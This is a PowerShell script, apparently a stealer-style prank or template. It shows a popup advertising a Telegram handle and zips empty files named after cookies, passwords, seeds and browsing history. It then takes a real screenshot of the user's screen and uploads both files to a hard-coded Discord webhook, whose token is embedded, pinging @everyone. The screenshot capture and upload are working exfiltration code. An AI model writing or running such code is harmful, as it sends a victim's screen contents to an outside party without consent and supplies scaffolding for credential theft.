# === Show popup ===
Add-Type -AssemblyName PresentationFramework
[System.Windows.MessageBox]::Show("t.me/earth2bob", "Info")

# === Config ===
$webhook = "https://discord.com/api/webhooks/1408229186736230561/fpS-xvoLGuRRsA5iebLeVg8xh1a-b1b5jkfxcjo6vEnTPz3glwbUlcZIAfOYYfihQGh8"
$zipName = "files.zip"
$dummyFiles = @("cookies.txt","seeds.txt","passwords.txt","history.txt")
$screenshotName = "screenshot.png"

# === Create dummy ZIP ===
Add-Type -AssemblyName System.IO.Compression.FileSystem
$zipFile = [System.IO.Compression.ZipFile]::Open($zipName, [System.IO.Compression.ZipArchiveMode]::Create)
foreach ($file in $dummyFiles) {
    $entry = $zipFile.CreateEntry($file)
    $writer = [System.IO.StreamWriter]::new($entry.Open())
    $writer.Write("") # empty file
    $writer.Close()
}
$zipFile.Dispose()

# === Take screenshot ===
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
$bmp = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height)
$graphics = [System.Drawing.Graphics]::FromImage($bmp)
$graphics.CopyFromScreen(0,0,0,0,$bmp.Size)
$bmp.Save($screenshotName)
$graphics.Dispose()
$bmp.Dispose()

# === Send to Discord webhook ===
$body = @{
    content = "@everyone @here t.me/earth2bob"
}

$files = @{
    file1 = Get-Item $zipName
    file2 = Get-Item $screenshotName
}

# Create multipart form manually
$boundary = "----WebKitFormBoundary$(Get-Random)"
$LF = "`r`n"
$bodyBytes = [System.Text.Encoding]::UTF8.GetBytes("")

$webClient = New-Object System.Net.WebClient
$webClient.Headers.Add("Content-Type","multipart/form-data; boundary=$boundary")

$formData = ""
# Add content
$formData += "--$boundary$LF"
$formData += "Content-Disposition: form-data; name=`"content`"$LF$LF"
$formData += "@everyone @here t.me/earth2bob$LF"

# Add files
foreach ($key in $files.Keys) {
    $file = $files[$key]
    $content = [System.IO.File]::ReadAllBytes($file.FullName)
    $formData += "--$boundary$LF"
    $formData += "Content-Disposition: form-data; name=`"$key`"; filename=`"$($file.Name)`"$LF"
    $formData += "Content-Type: application/octet-stream$LF$LF"
    $formData += [System.Text.Encoding]::UTF8.GetString($content) + $LF
}
$formData += "--$boundary--$LF"

Invoke-RestMethod -Uri $webhook -Method Post -Body $formData -ContentType "multipart/form-data; boundary=$boundary"
